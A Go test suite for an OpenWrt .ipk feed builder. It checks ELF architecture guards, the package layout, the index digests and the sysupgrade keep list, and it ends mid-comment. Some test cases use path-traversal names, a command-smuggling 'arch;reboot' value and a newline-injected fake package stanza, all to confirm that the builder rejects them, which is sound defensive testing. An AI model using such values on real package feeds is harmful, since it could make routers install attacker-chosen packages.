package main

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"io/fs"
	"net"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"slices"
	"sort"
	"strconv"
	"strings"
	"testing"
	"time"
)

// fakeELF is the smallest payload that survives the round trip byte for byte
// while still carrying a readable ELF identity. A real cross-compiled binary is
// 40 MB and would make this test the slowest thing in `go test ./...` for no
// extra coverage; the header is what ipkbuild reads, so it is the part that has
// to be real.
func fakeELF(class byte, machine uint16, payload string) []byte {
	return fakeELFType(class, machine, etExec, elfData2LSB, payload)
}

// fakeELFType builds the same header with an explicit e_type and EI_DATA
// byte, so the guard's type and endianness checks can be exercised rather
// than only the class and machine ones.
func fakeELFType(class byte, machine, etype uint16, eiData byte, payload string) []byte {
	hdr := make([]byte, 64)
	copy(hdr, "\x7fELF")
	hdr[4] = class  // EI_CLASS
	hdr[5] = eiData // EI_DATA
	hdr[6] = 1      // EI_VERSION: EV_CURRENT
	hdr[16] = byte(etype)
	hdr[17] = byte(etype >> 8)
	hdr[18] = byte(machine)
	hdr[19] = byte(machine >> 8)
	return append(hdr, []byte(payload)...)
}

var fakeBinary = fakeELF(elfClass64, emX8664, "fake-router-binary\n")

// fakeArmBinary is a second, distinguishable payload: the alias tests need to
// prove that one binary is packed under several architecture names unchanged.
var fakeArmBinary = fakeELF(elfClass64, emAArch64, "fake-arm-binary-different\n")

// assetsDir resolves the packaging directory from the test's own location, so
// the test does not depend on the working directory the runner picks.
func assetsDir(t *testing.T) string {
	t.Helper()
	dir, err := filepath.Abs(filepath.Join("..", "..", "openwrt"))
	if err != nil {
		t.Fatalf("resolve assets dir: %v", err)
	}
	if _, err := os.Stat(filepath.Join(dir, "control.in")); err != nil {
		t.Fatalf("packaging assets missing at %s: %v", dir, err)
	}
	return dir
}

// targets is the architecture set the tests build: one alias pair sharing a
// binary plus one distinct binary, which is what the real Makefile produces.
func targets(t *testing.T) []archTarget {
	t.Helper()
	dir := t.TempDir()
	amd := filepath.Join(dir, "linux-amd64")
	arm := filepath.Join(dir, "linux-arm64")
	if err := os.WriteFile(amd, fakeBinary, 0o755); err != nil {
		t.Fatalf("write amd binary: %v", err)
	}
	if err := os.WriteFile(arm, fakeArmBinary, 0o755); err != nil {
		t.Fatalf("write arm binary: %v", err)
	}
	return []archTarget{
		{arch: "x86_64", bin: amd},
		{arch: "aarch64_generic", bin: arm},
		{arch: "aarch64_cortex-a53", bin: arm},
	}
}

// buildOnce produces a full feed tree in a temp dir and returns it.
func buildOnce(t *testing.T) string {
	t.Helper()
	dist := t.TempDir()
	if err := run("1.9.14", dist, assetsDir(t), "", targets(t)); err != nil {
		t.Fatalf("ipkbuild run: %v", err)
	}
	return dist
}

// The main package's payload is the binary plus the main-owned scripts, so it
// does not depend on the architecture name: two arch names that point at one
// binary must produce byte-identical data tarballs, which is what lets the
// builder gzip the ~50 MB payload once instead of once per arch. The assertion
// is the correctness half of that reuse - a memo that returned one arch's bytes
// for another would silently ship the wrong binary - and the control half is
// asserted too, because the two containers still name their own arch.
func TestSharedPayloadPerBinary(t *testing.T) {
	dist := t.TempDir()
	dir := t.TempDir()
	bin := filepath.Join(dir, "linux-arm64")
	if err := os.WriteFile(bin, fakeArmBinary, 0o755); err != nil {
		t.Fatalf("write binary: %v", err)
	}
	shared := []archTarget{
		{arch: "aarch64_generic", bin: bin},
		{arch: "aarch64_cortex-a53", bin: bin},
	}
	if err := run("1.9.14", dist, assetsDir(t), "", shared); err != nil {
		t.Fatalf("ipkbuild run: %v", err)
	}
	members := map[string]map[string][]byte{}
	for _, arch := range []string{"aarch64_generic", "aarch64_cortex-a53"} {
		blob, err := os.ReadFile(filepath.Join(
			dist, arch, "9router-go_1.9.14_"+arch+".ipk"))
		if err != nil {
			t.Fatalf("read %s ipk: %v", arch, err)
		}
		m, err := parseIpk(blob)
		if err != nil {
			t.Fatalf("parse %s ipk: %v", arch, err)
		}
		members[arch] = untarGz(t, m[2]["data.tar.gz"])
	}
	if !bytes.Equal(members["aarch64_generic"]["usr/libexec/9router-go/9router-go"],
		members["aarch64_cortex-a53"]["usr/libexec/9router-go/9router-go"]) {
		t.Error("two arch names over one binary produced different payloads: " +
			"the shared tarball is not the same bytes")
	}
	for _, arch := range []string{"aarch64_generic", "aarch64_cortex-a53"} {
		blob, err := os.ReadFile(filepath.Join(
			dist, arch, "9router-go_1.9.14_"+arch+".ipk"))
		if err != nil {
			t.Fatalf("reread %s ipk: %v", arch, err)
		}
		m, err := parseIpk(blob)
		if err != nil {
			t.Fatalf("reparse %s ipk: %v", arch, err)
		}
		ctl := string(untarGz(t, m[1]["control.tar.gz"])["control"])
		if !strings.Contains(ctl, "Architecture: "+arch+"\n") {
			t.Errorf("%s control does not name its own arch:\n%s", arch, ctl)
		}
	}
}

func TestFeedContents(t *testing.T) {
	dist := buildOnce(t)

	for _, tc := range []struct{ arch, binary string }{
		{"x86_64", "9router-go_1.9.14_x86_64.ipk"},
		{"aarch64_generic", "9router-go_1.9.14_aarch64_generic.ipk"},
		{"aarch64_cortex-a53", "9router-go_1.9.14_aarch64_cortex-a53.ipk"},
	} {
		archDir := filepath.Join(dist, tc.arch)
		entries, err := os.ReadDir(archDir)
		if err != nil {
			t.Fatalf("read output for %s: %v", tc.arch, err)
		}
		want := map[string]bool{
			tc.binary:                            false,
			"luci-app-9router-go_1.9.14_all.ipk": false,
			"Packages":                           false,
			"Packages.gz":                        false,
		}
		for _, e := range entries {
			if _, ok := want[e.Name()]; !ok {
				t.Errorf("%s: unexpected file %s", tc.arch, e.Name())
				continue
			}
			want[e.Name()] = true
		}
		for name, seen := range want {
			if !seen {
				t.Errorf("%s: missing %s", tc.arch, name)
			}
		}
	}
}

func TestPackagesIndexMatchesFiles(t *testing.T) {
	dist := buildOnce(t)
	archDir := filepath.Join(dist, "aarch64_cortex-a53")

	raw, err := os.ReadFile(filepath.Join(archDir, "Packages"))
	if err != nil {
		t.Fatalf("read Packages: %v", err)
	}
	// Packages.gz must decode to exactly the bytes opkg reads from the plain
	// file: a stale .gz is what makes a feed appear to have no update.
	gzRaw, err := os.ReadFile(filepath.Join(archDir, "Packages.gz"))
	if err != nil {
		t.Fatalf("read Packages.gz: %v", err)
	}
	zr, err := gzip.NewReader(bytes.NewReader(gzRaw))
	if err != nil {
		t.Fatalf("open Packages.gz: %v", err)
	}
	gunzipped, err := io.ReadAll(zr)
	if err != nil {
		t.Fatalf("read Packages.gz: %v", err)
	}
	if !bytes.Equal(gunzipped, raw) {
		t.Fatalf("Packages.gz does not match Packages (%d vs %d bytes)", len(gunzipped), len(raw))
	}

	stanzas := indexStanzas(t, string(raw))
	if len(stanzas) != 2 {
		t.Fatalf("expected 2 stanzas, got %d", len(stanzas))
	}
	for _, s := range stanzas {
		file := s["Filename"]
		info, err := os.Stat(filepath.Join(archDir, file))
		if err != nil {
			t.Errorf("stanza for %s names missing file %s: %v", s["Package"], file, err)
			continue
		}
		// Size and digest in the index are what opkg verifies a download
		// against. A wrong Size truncates the install; a wrong SHA256sum is
		// reported as a corrupt package.
		if s["Size"] != strconv.FormatInt(info.Size(), 10) {
			t.Errorf("%s: Size %s, file is %d bytes", s["Package"], s["Size"], info.Size())
		}
		if len(s["SHA256sum"]) != 64 {
			t.Errorf("%s: SHA256sum %q is not a sha256 hex digest", s["Package"], s["SHA256sum"])
		}
		// The length cannot see a digest that is the wrong one, and a
		// stanza naming the wrong bytes is opkg's fatal install error,
		// not a cosmetic one: every `opkg install` of that package
		// answers "sha256 mismatch" and the feed looks broken while
		// every local gate stays green. So the field is compared with
		// the digest of the file it names, which is the only way to
		// prove the index describes the artifact sitting beside it.
		blob, err := os.ReadFile(filepath.Join(archDir, file))
		if err != nil {
			t.Errorf("stanza for %s names unreadable file %s: %v", s["Package"], file, err)
			continue
		}
		sum := sha256.Sum256(blob)
		if got := hex.EncodeToString(sum[:]); got != s["SHA256sum"] {
			t.Errorf("%s: SHA256sum %s, the file it names hashes to %s", s["Package"], s["SHA256sum"], got)
		}
		if s["Version"] != "1.9.14" {
			t.Errorf("%s: Version %q", s["Package"], s["Version"])
		}
		// opkg compares this field to DISTRIB_ARCH and nothing else, so it has
		// to be the directory's architecture, not a generic name.
		if s["Package"] == "9router-go" && s["Architecture"] != "aarch64_cortex-a53" {
			t.Errorf("9router-go Architecture = %q, want aarch64_cortex-a53", s["Architecture"])
		}
	}
}

// TestOneBinaryManyArchNames is the reason the -arch flag exists: the same file
// must be packaged under every OpenWrt name it is valid for, byte for byte, so
// an armvirt/64 image and a mediatek/mt7622 one can both install it.
func TestOneBinaryManyArchNames(t *testing.T) {
	dist := buildOnce(t)

	var first []byte
	for _, arch := range []string{"aarch64_generic", "aarch64_cortex-a53"} {
		path := filepath.Join(dist, arch, "9router-go_1.9.14_"+arch+".ipk")
		blob, err := os.ReadFile(path)
		if err != nil {
			t.Fatalf("read %s: %v", arch, err)
		}
		members, err := parseIpk(blob)
		if err != nil {
			t.Fatalf("parse %s: %v", arch, err)
		}
		data := untarGz(t, members[2]["data.tar.gz"])
		bin := data["usr/libexec/9router-go/9router-go"]
		if !bytes.Equal(bin, fakeArmBinary) {
			t.Fatalf("%s: packed binary differs from the arm64 input", arch)
		}
		if first == nil {
			first = bin
		} else if !bytes.Equal(first, bin) {
			t.Fatalf("%s: binary differs from the other alias", arch)
		}
	}

	// The amd64 package must carry its own binary, not the arm one.
	blob, err := os.ReadFile(filepath.Join(dist, "x86_64", "9router-go_1.9.14_x86_64.ipk"))
	if err != nil {
		t.Fatalf("read x86_64 package: %v", err)
	}
	members, err := parseIpk(blob)
	if err != nil {
		t.Fatalf("parse ipk: %v", err)
	}
	bin := untarGz(t, members[2]["data.tar.gz"])["usr/libexec/9router-go/9router-go"]
	if !bytes.Equal(bin, fakeBinary) {
		t.Error("x86_64 package carries the wrong binary")
	}
}

// TestRefusesPayloadForTheWrongArchitecture pins the failure that shipped: the
// Makefile mapped the 32-bit OpenWrt names (arm_cortex-*) onto the 64-bit
// linux-arm64 asset, so opkg accepted the package and the router failed at exec
// with "Exec format error". The ELF header, not the file name, decides.
func TestRefusesPayloadForTheWrongArchitecture(t *testing.T) {
	dir := t.TempDir()
	write := func(name string, data []byte) string {
		path := filepath.Join(dir, name)
		if err := os.WriteFile(path, data, 0o755); err != nil {
			t.Fatalf("write %s: %v", name, err)
		}
		return path
	}
	arm64 := write("linux-arm64", fakeELF(elfClass64, emAArch64, "arm64\n"))
	arm32 := write("linux-arm", fakeELF(elfClass32, emARM, "arm32\n"))
	// e_type ET_REL: a relocatable object, the payload `go build` writes
	// without the link step. Its class and machine are exactly right for
	// aarch64, which is why reading only those two fields built a full,
	// successful package around it - opkg installs it and the router cannot
	// exec it. e_type is the one field that separates the two.
	armRel := write("linux-arm64-rel", fakeELFType(elfClass64, emAArch64, etRel, elfData2LSB, "relocatable\n"))
	// EI_DATA = 2 (ELFDATA2MSB): a big-endian header whose class and machine
	// are exactly right for aarch64. e_machine is read as a little-endian u16,
	// so the guard validated a byte-swapped number and the package died at
	// exec with "Exec format error". The little-endian control beside it is
	// the same header with EI_DATA = 1, which still has to build.
	armBE := write("linux-arm64-be", fakeELFType(elfClass64, emAArch64, etExec, 2, "big-endian\n"))
	// The names a Makefile passes carry the shape test, which is
	// case-insensitive, but the identity table it reaches is lowercase-keyed:
	// a spelling that differs only in case passes the shape check, misses the
	// table, and its payload is never read at all. The mixed-case rows below
	// are what that gap builds today - a package around an unchecked binary,
	// filed under a name opkg can never match.
	x86 := write("linux-i386", fakeELF(elfClass32, emI386, "i386\n"))
	x64 := write("linux-amd64", fakeBinary)
	cases := []struct {
		name string
		arch string
		bin  string
		want string
	}{
		{"64-bit binary under a 32-bit name", "arm_cortex-a9_vfpv3", arm64, "32-bit ARM (armv7)"},
		{"32-bit binary under a 64-bit name", "aarch64_generic", arm32, "64-bit ARM (aarch64)"},
		{"relocatable object under a matching name", "aarch64_generic", armRel, "ET_REL"},
		{"big-endian payload under a little-endian architecture", "aarch64_generic", armBE, "little-endian"},
		{"little-endian payload still builds", "aarch64_generic", arm64, ""},
		{"mixed-case 64-bit name with a 32-bit payload", "X86_64", x86, "64-bit x86 (x86-64)"},
		{"mixed-case aarch64 name with a 32-bit payload", "AArch64_Generic", arm32, "64-bit ARM (aarch64)"},
		{"mixed-case name with the matching payload", "X86_64", x64, ""},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			out := t.TempDir()
			err := run("1.9.14", out, assetsDir(t), "", []archTarget{{arch: c.arch, bin: c.bin}})
			if c.want == "" {
				if err != nil {
					t.Fatalf("run(%s, %s) = %v, want a build", c.arch, c.bin, err)
				}
				return
			}
			if err == nil || !strings.Contains(err.Error(), c.want) {
				t.Fatalf("run(%s, %s) = %v, want an error naming %q", c.arch, c.bin, err, c.want)
			}
			if entries, _ := os.ReadDir(out); len(entries) != 0 {
				t.Errorf("a refused build wrote %d entries; the output dir must stay empty", len(entries))
			}
		})
	}
	// The arch name is a path component (the output directory), part of the
	// .ipk filename and the feed index's Architecture field, and nothing
	// checked its shape: a name carrying '/' or '..' wrote a directory
	// outside -out before the write failed, a space broke the feed stanza,
	// and every name still reached the package and the index. Each spelling
	// below is refused whole - naming the arch, with an output dir nothing
	// was written into, and no package beside it.
	for _, arch := range []string{
		"../../escaped",
		"..",
		"a b",
		"x86_64/",
		"/x86_64",
		"x86_64//evil",
		"arm .",
		"-arm",
		"_arm",
		"arch;reboot",
	} {
		t.Run("arch name %q is refused", func(t *testing.T) {
			out := t.TempDir()
			// A slash-spelled name's escape is the directory itself, and it
			// exists before the write fails: the unguarded build created it
			// outside -out, which is the whole defect. Measured against the
			// state before the run, so a directory an earlier case (or an
			// earlier RED run) left behind is not flagged as this one's.
			escaped := filepath.Join(out, arch)
			escapedExisted := false
			if _, statErr := os.Stat(escaped); statErr == nil {
				escapedExisted = true
			}
			err := run("1.9.14", out, assetsDir(t), "", []archTarget{{arch: arch, bin: arm64}})
			if err == nil || !strings.Contains(err.Error(), arch) {
				t.Fatalf("run(arch=%q) = %v, want an error naming the arch", arch, err)
			}
			if entries, _ := os.ReadDir(out); len(entries) != 0 {
				t.Errorf("arch %q wrote %d entries; the output dir must stay empty", arch, len(entries))
			}
			sibling := filepath.Join(filepath.Dir(out), "9router-go_1.9.14_"+arch+".ipk")
			if _, statErr := os.Stat(sibling); statErr == nil {
				t.Errorf("arch %q wrote a package outside -out: %s", arch, sibling)
			}
			if strings.Contains(arch, "/") {
				if _, statErr := os.Stat(escaped); statErr == nil && !escapedExisted {
					t.Errorf("arch %q created a directory outside -out: %s", arch, escaped)
				}
			}
		})
	}
	// The other edge: the names the Makefile actually passes all carry the
	// shape, so the guard cannot be one that refuses a real build. Uses
	// only symbols that predate the guard, so this loop is RED-proof
	// material: it compiles and passes either way.
	for _, arch := range []string{"x86_64", "aarch64_generic", "arm_cortex-a15_neon-vfpv4"} {
		t.Run("arch %q still builds", func(t *testing.T) {
			out := t.TempDir()
			bin := arm64
			switch arch {
			case "x86_64":
				bin = write("linux-amd64-arch-check", fakeBinary)
			case "arm_cortex-a15_neon-vfpv4":
				bin = arm32
			}
			if err := run("1.9.14", out, assetsDir(t), "", []archTarget{{arch: arch, bin: bin}}); err != nil {
				t.Errorf("run(arch=%q) = %v, want a build", arch, err)
			}
		})
	}
}

// TestVersionShapeIsEnforced pins the shape -version must have. The value is
// pasted into the on-disk .ipk filename and into the stanza's Filename,
// while the write path is filepath.Join, which cleans `..` away: the two then
// disagree, so opkg downloads a package named by a stanza that resolves to
// nothing. A slash survives long enough to abort the build with a raw ENOENT
// naming an impossible path, and a version nobody can map back to a release
// ships in the feed index either way.
func TestVersionShapeIsEnforced(t *testing.T) {
	for _, v := range []string{"", "../../evil", "1.9.14/x", "..", " "} {
		out := t.TempDir()
		err := run(v, out, assetsDir(t), "", targets(t))
		if err == nil {
			t.Errorf("run(-version %q) built a package; the index would name a file that does not exist", v)
			continue
		}
		if !strings.Contains(err.Error(), "-version") {
			t.Errorf("run(-version %q) = %v, want an error naming the flag", v, err)
		}
		if entries, _ := os.ReadDir(out); len(entries) != 0 {
			t.Errorf("a refused build wrote %d entries; the output dir must stay empty", len(entries))
		}
	}
	// The spellings a release actually uses must still build: a plain release
	// number and a pre-release with a dot and a hyphen in it.
	for _, v := range []string{"1.9.14", "1.9.18-exp.11"} {
		out := t.TempDir()
		if err := run(v, out, assetsDir(t), "", targets(t)); err != nil {
			t.Errorf("run(-version %q) = %v, want a build", v, err)
		}
	}
}

// TestBaseURLRejectsWhitespace pins what -base-url may be. The value is
// interpolated into the line-oriented Packages index verbatim, so a newline
// closes the real stanza and opens an attacker-chosen one: opkg reads
// `Package: evil` as a second package that hides the one the operator asked
// for. A space does the quieter version of the same thing — it breaks the
// Filename field opkg resolves the download against.
func TestBaseURLRejectsWhitespace(t *testing.T) {
	for _, tc := range []struct {
		name string
		url  string
		ok   bool
	}{
		{"empty keeps the index relative", "", true},
		{"a release download URL", "https://h/r/", true},
		{"a newline injects a stanza", "http://x\nPackage: evil\nVersion: 9", false},
		{"a space breaks the Filename", "http://x y", false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			out := t.TempDir()
			err := run("1.9.14", out, assetsDir(t), tc.url, targets(t))
			index := filepath.Join(out, "x86_64", "Packages")
			raw, readErr := os.ReadFile(index)
			if !tc.ok {
				if err == nil {
					t.Fatalf("run(-base-url %q) built the feed; a whitespace value reaches the index verbatim", tc.url)
				}
				if !strings.Contains(err.Error(), "-base-url") {
					t.Errorf("run(-base-url %q) = %v, want an error naming the flag", tc.url, err)
				}
				if readErr == nil {
					t.Errorf("a refused build wrote %s:\n%s", index, raw)
				}
				return
			}
			if err != nil {
				t.Fatalf("run(-base-url %q) = %v, want a build", tc.url, err)
			}
			if readErr != nil {
				t.Fatalf("read %s: %v", index, readErr)
			}
			if got := indexStanzas(t, string(raw)); len(got) != 2 {
				t.Fatalf("expected 2 stanzas, got %d:\n%s", len(got), raw)
			}
			if bytes.Contains(raw, []byte("Package: evil")) {
				t.Errorf("the index carries an injected stanza:\n%s", raw)
			}
			for _, s := range indexStanzas(t, string(raw)) {
				if strings.ContainsAny(s["Filename"], " \t\r\n") {
					t.Errorf("Filename %q is not one line", s["Filename"])
				}
			}
		})
	}
}

// TestRefusesAnEmptyPackagingAsset pins the build-time refusal for a zero-byte
// asset. read() used to return whatever os.ReadFile gave, and every downstream
// reader answers the empty string rather than failing: readMetadata falls back
// to hardcoded maintainer/license, an empty 9router-go-feed ships and is called
// by postinst, and the package installs with a service that cannot start. One
// check in read() has to cover them all.
func TestRefusesAnEmptyPackagingAsset(t *testing.T) {
	src := assetsDir(t)
	for _, rel := range []string{"control.in", "postinst", "9router-go-feed"} {
		t.Run(rel, func(t *testing.T) {
			dir := t.TempDir()
			copyAssetsTree(t, src, dir)
			if err := os.WriteFile(filepath.Join(dir, filepath.FromSlash(rel)), nil, 0o644); err != nil {
				t.Fatalf("truncate %s: %v", rel, err)
			}
			if _, err := loadAssets(dir); err == nil || !strings.Contains(err.Error(), rel) {
				t.Errorf("loadAssets with an empty %s = %v, want an error naming it", rel, err)
			}
		})
	}
	// The tree that ships today still loads: the refusal is about emptiness,
	// not about a file this list does not know.
	if _, err := loadAssets(src); err != nil {
		t.Errorf("loadAssets on the shipped tree = %v, want no error", err)
	}
}

// copyAssetsTree makes a writable copy of the packaging directory, so a case
// can truncate one file without touching the tree every other test reads.
func copyAssetsTree(t *testing.T, src, dst string) {
	t.Helper()
	if err := filepath.WalkDir(src, func(path string, d fs.DirEntry, err error) error {
		if err != nil {
			return err
		}
		rel, err := filepath.Rel(src, path)
		if err != nil {
			return err
		}
		target := filepath.Join(dst, rel)
		if d.IsDir() {
			return os.MkdirAll(target, 0o755)
		}
		b, err := os.ReadFile(path)
		if err != nil {
			return err
		}
		// 0644 whatever the source carries: DirEntry.Type() holds only the
		// type bits, and a mode of 0 would make the copy unreadable to the
		// case that is about to truncate one file in it.
		return os.WriteFile(target, b, 0o644)
	}); err != nil {
		t.Fatalf("copy %s to %s: %v", src, dst, err)
	}
}

// TestRejectsAnArchNamedTwice pins the silent overwrite. -arch is append-only
// and the list is sorted then packed as given, so two entries with the same
// name build twice into the same <out>/<arch>/ directory: the second .ipk
// overwrites the first and the last Packages rewrite hides the fact, so the
// shipped package can carry the other target's binary while the earlier
// validation already passed for a file that is gone.
func TestRejectsAnArchNamedTwice(t *testing.T) {
	for _, tc := range []struct {
		name   string
		arches []archTarget
		ok     bool
	}{
		{
			name: "the same architecture named twice",
			arches: []archTarget{
				{arch: "aarch64_generic", bin: "linux-arm64"},
				{arch: "aarch64_generic", bin: "linux-arm64"},
			},
		},
		{
			name: "the same architecture from two paths",
			arches: []archTarget{
				{arch: "x86_64", bin: "linux-amd64"},
				{arch: "x86_64", bin: "copy-of-linux-amd64"},
			},
		},
		{
			name: "distinct names sharing one binary",
			arches: []archTarget{
				{arch: "aarch64_generic", bin: "linux-arm64"},
				{arch: "aarch64_cortex-a53", bin: "linux-arm64"},
			},
			ok: true,
		},
	} {
		t.Run(tc.name, func(t *testing.T) {
			dir := t.TempDir()
			write := func(name string, data []byte) string {
				path := filepath.Join(dir, name)
				if err := os.WriteFile(path, data, 0o755); err != nil {
					t.Fatalf("write %s: %v", name, err)
				}
				return path
			}
			arches := make([]archTarget, len(tc.arches))
			for i, a := range tc.arches {
				payload := fakeBinary
				if strings.HasPrefix(a.arch, "aarch64") {
					payload = fakeArmBinary
				}
				arches[i] = archTarget{arch: a.arch, bin: write(a.bin, payload)}
			}
			out := t.TempDir()
			err := run("1.9.14", out, assetsDir(t), "", arches)
			if !tc.ok {
				if err == nil {
					t.Fatalf("run(-arch %v) built the feed; a repeated name overwrites its own package", tc.arches)
				}
				if !strings.Contains(err.Error(), "given twice") {
					t.Errorf("run(-arch %v) = %v, want an error naming the repeat", tc.arches, err)
				}
				if entries, _ := os.ReadDir(out); len(entries) != 0 {
					t.Errorf("a refused build wrote %d entries; the output dir must stay empty", len(entries))
				}
				return
			}
			if err != nil {
				t.Fatalf("run(-arch %v) = %v, want a build", tc.arches, err)
			}
		})
	}
}

func TestIpkArchiveLayout(t *testing.T) {
	dist := buildOnce(t)
	path := filepath.Join(dist, "aarch64_generic", "9router-go_1.9.14_aarch64_generic.ipk")

	blob, err := os.ReadFile(path)
	if err != nil {
		t.Fatalf("read ipk: %v", err)
	}
	// The container is the whole point of this test: opkg 2022-02-24, which
	// ships in both 18.06.9 and 23.05.5, rejects an `ar` archive with
	// "Malformed package file" and reads a gzip'd tar. Official OpenWrt
	// packages are the tarball, so a regression here breaks every install.
	if !bytes.HasPrefix(blob, []byte{0x1f, 0x8b}) {
		t.Fatalf("ipk is not gzip-compressed (opkg rejects ar): first bytes % x", blob[:2])
	}
	members, err := parseIpk(blob)
	if err != nil {
		t.Fatalf("parse ipk: %v", err)
	}
	if len(members) != 3 {
		t.Fatalf("expected 3 ipk members, got %d", len(members))
	}
	if got := string(members[0]["debian-binary"]); got != "2.0\n" {
		t.Errorf("debian-binary = %q, want %q", got, "2.0\n")
	}

	control := untarGz(t, members[1]["control.tar.gz"])
	for _, name := range []string{"control", "postinst", "prerm", "conffiles"} {
		if _, ok := control[name]; !ok {
			t.Errorf("control.tar.gz missing %s", name)
		}
	}
	ctl := string(control["control"])
	for _, field := range []string{"Package: 9router-go", "Version: 1.9.14", "Architecture: aarch64_generic", "Installed-Size: "} {
		if !strings.Contains(ctl, field) {
			t.Errorf("control lacks %q", field)
		}
	}
	// The trust store has two names across the supported releases and 18.06's
	// opkg cannot express "either", so a hard dependency would make the package
	// uninstallable on one of them. postinst warns instead.
	if strings.Contains(ctl, "Depends: ca-") {
		t.Errorf("control depends on a trust-store name that only exists on some releases: %q", ctl)
	}
	postinst := string(control["postinst"])
	if !strings.Contains(postinst, "no CA bundle found") {
		t.Error("postinst does not warn when no CA bundle is present")
	}
	if strings.Contains(ctl, "TODO") || strings.Contains(ctl, "example.com") {
		t.Errorf("control contains a placeholder:\n%s", ctl)
	}
	// The version must be substituted, or opkg cannot tell an upgrade from a
	// reinstall of the same version.
	if strings.Contains(string(control["postinst"]), "@VERSION@") {
		t.Error("postinst still contains the @VERSION@ placeholder")
	}
	if !strings.Contains(string(control["postinst"]), "1.9.14") {
		t.Error("postinst does not carry the package version")
	}

	data := untarGz(t, members[2]["data.tar.gz"])
	bin, ok := data["usr/libexec/9router-go/9router-go"]
	if !ok {
		t.Fatalf("data.tar.gz missing the package binary; has %v", keys(data))
	}
	if !bytes.Equal(bin, fakeArmBinary) {
		t.Error("packaged binary differs from the input")
	}
	for _, name := range []string{
		"usr/bin/9router-go",
		"usr/bin/9router-go-feed",
		"usr/bin/9router-go-backup",
		"usr/bin/9router-go-healthcheck",
		"etc/init.d/9router-go",
		"etc/config/9router-go",
	} {
		if _, ok := data[name]; !ok {
			t.Errorf("data.tar.gz missing %s", name)
		}
	}
	// The LuCI tree belongs to the other package, and shipping it twice would
	// make the two packages own the same file.
	for name := range data {
		if strings.Contains(name, "/luci/") {
			t.Errorf("main package must not ship LuCI files, found %s", name)
		}
	}
}

// TestEveryFileInThePackagingTreeIsPacked pins the reverse direction of the
// two layout tests: TestIpkArchiveLayout and TestIpkMemberModes read the
// members the hand-maintained list in loadAssets produces, while nothing
// reads the list against the tree. A file added under openwrt/ that nobody
// adds to `files` ships in no package — the build installs without it and no
// test, doc or message says so.
func TestEveryFileInThePackagingTreeIsPacked(t *testing.T) {
	src := assetsDir(t)
	if unpacked := unpackedFiles(t, src); len(unpacked) != 0 {
		t.Errorf("files under %s that loadAssets does not ship: %v", src, unpacked)
	}

	// The bite: the walk is what makes an omitted file fail. A tree that
	// gains a file nobody lists — a README dropped beside the LuCI members,
	// say — keeps building both packages, installs without it and says so
	// nowhere; here the run names it.
	dir := t.TempDir()
	copyAssetsTree(t, src, dir)
	drop := "luci-app-9router-go/README.md"
	if err := os.WriteFile(filepath.Join(dir, filepath.FromSlash(drop)), []byte("notes\n"), 0o644); err != nil {
		t.Fatalf("write %s: %v", drop, err)
	}
	if unpacked := unpackedFiles(t, dir); len(unpacked) != 1 || unpacked[0] != drop {
		t.Errorf("a file the list omits must be named as unpacked, got %v", unpacked)
	}
}

// unpackedFiles walks a packaging tree and reports the files loadAssets does
// not ship. A file that belongs in the tree without shipping (documentation,
// tooling) is named in notShipped, once, with the reason — an entry is a
// decision, whereas an unnamed omission is the defect this walk catches.
func unpackedFiles(t *testing.T, dir string) []string {
	t.Helper()
	a, err := loadAssets(dir)
	if err != nil {
		t.Fatalf("loadAssets(%s): %v", dir, err)
	}
	shipped := make(map[string]bool, len(a.scripts)+1)
	for _, f := range a.scripts {
		shipped[f.src] = true
	}
	// control.in is the control template, read before the list: it is
	// packaged, but through a.controlTemplate rather than a.scripts.
	shipped["control.in"] = true
	var unpacked []string
	if err := filepath.WalkDir(dir, func(path string, d fs.DirEntry, err error) error {
		if err != nil {
			return err
		}
		// Directories carry nothing to ship, and a non-regular file is a
		// packaging defect of its own kind; this walk is about regular
		// files that no member names.
		if !d.Type().IsRegular() {
			return nil
		}
		rel, err := filepath.Rel(dir, path)
		if err != nil {
			return err
		}
		rel = filepath.ToSlash(rel)
		if shipped[rel] || notShipped[rel] != "" {
			return nil
		}
		unpacked = append(unpacked, rel)
		return nil
	}); err != nil {
		t.Fatalf("walk %s: %v", dir, err)
	}
	sort.Strings(unpacked)
	return unpacked
}

// notShipped names files that stay in the packaging tree without shipping.
// The shipped tree has none today, which is the point of the walk.
var notShipped = map[string]string{}

// TestSysupgradeKeepsDatabase pins the difference between a firmware flash
// that keeps the operator's gateway and one that wipes it.
//
// OpenWrt's sysupgrade preserves only what /etc/sysupgrade.conf and
// /lib/upgrade/keep.d/* name, plus changed conffiles. The default keep set is
// base-files-essential (a handful of /etc files) and a commented-out
// /etc/sysupgrade.conf, so nothing this package owns is preserved unless the
// package ships a keep.d drop-in. Before this test existed the package shipped
// none, and the database was discarded on every flash while the documentation
// promised otherwise.
func TestSysupgradeKeepsDatabase(t *testing.T) {
	dist := buildOnce(t)
	blob, err := os.ReadFile(filepath.Join(dist, "x86_64", "9router-go_1.9.14_x86_64.ipk"))
	if err != nil {
		t.Fatalf("read ipk: %v", err)
	}
	members, err := parseIpk(blob)
	if err != nil {
		t.Fatalf("parse ipk: %v", err)
	}
	data := untarGz(t, members[2]["data.tar.gz"])
	raw, ok := data["lib/upgrade/keep.d/9router-go"]
	if !ok {
		t.Fatalf("package ships no /lib/upgrade/keep.d/9router-go; sysupgrade would discard the database")
	}
	// Comments and blank lines are stripped by sysupgrade's own reader
	// (`sed -ne '/^[[:space:]]*$/d; /^#/d; p'`), so only the paths are compared.
	var kept []string
	for _, line := range strings.Split(string(raw), "\n") {
		line = strings.TrimSpace(line)
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		kept = append(kept, line)
	}
	for _, want := range []string{
		"/etc/9router-go/runtime-version", "/etc/9router-go/sysupgrade-data-dir",
		"/opt/9router/db", "/opt/9router/uploads",
	} {
		found := false
		for _, got := range kept {
			if got == want {
				found = true
				break
			}
		}
		if !found {
			t.Errorf("keep.d does not name %s; paths are %v", want, kept)
		}
	}
	// The binary copy must NOT be in the keep list: it is ~52 MB, sysupgrade
	// stages its backup in /tmp (RAM), and postinst rewrites the copy anyway.
	// Listing it turns a firmware flash on a 128 MB router into an OOM event.
	for _, got := range kept {
		if strings.Contains(got, "/bin") {
			t.Errorf("keep.d must not name binaries (%s): the backup is staged in RAM", got)
		}
	}
	// The scheduled database copies must not ride along either. backup/ holds
